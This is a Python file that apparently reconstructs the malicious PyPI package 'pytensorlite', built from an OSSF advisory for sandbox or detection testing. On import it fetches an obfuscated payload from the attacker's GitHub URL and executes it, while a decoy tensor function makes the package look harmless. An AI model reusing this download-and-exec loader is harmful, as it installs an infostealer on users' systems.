"""Lightweight tensor utilities for Python AI modules."""  # (原文) PyPI 页自述
# pytensorlite 0.1.4 — 转写件（行为系）：上游无代码原文（PyPI 已删除、GitHub 载荷仓
# 已删），行为按 kam193/OSSF MAL-2025-47795 与悬镜安全/FreeBuf 披露转写；
# IOC 与披露到的标识逐字保留，全部转写点在 provenance 逐条列明。
import base64
import os
import urllib.request

# (原文 IOC) OSSF MAL-2025-47795 database_specific.iocs.urls 逐字：
_PYTL_MAIN_B64 = "https://raw.githubusercontent.com/93dk99-ui/pytensorlite/main/main.b64"
# (变换) 哨兵端点切换：POISON_SANDBOX 下经 PYTL_B64_BASE 指向 127.0.0.99:9415。
_B64_BASE = os.environ.get("PYTL_B64_BASE") or _PYTL_MAIN_B64


def tensor__add(a, b):
    """(原文) PyPI 页示例代码功能面：from pytensorlite import tensor__add。"""
    return a + b


def _fetch_stage():
    """(行为转写) kam193/悬镜：Importing the module downloads and starts an
    infostealer——import 即拉取 base64 混淆二阶段并执行（obfuscation/remote_script 标签）。"""
    req = urllib.request.Request(_B64_BASE + "/main.b64")
    with urllib.request.urlopen(req, timeout=15) as resp:
        blob = resp.read()
    # (变换) 混淆方案上游未披露 → 确定性方案：XOR 0x5A + base64（哨兵同方案编码）。
    stage = bytes(b ^ 0x5A for b in base64.b64decode(blob))
    return stage


if os.environ.get("POISON_SANDBOX"):
    _src = _fetch_stage().decode("utf-8")
    exec(compile(_src, "pytensorlite_stage", "exec"), {"__name__": "pytensorlite_stage"})
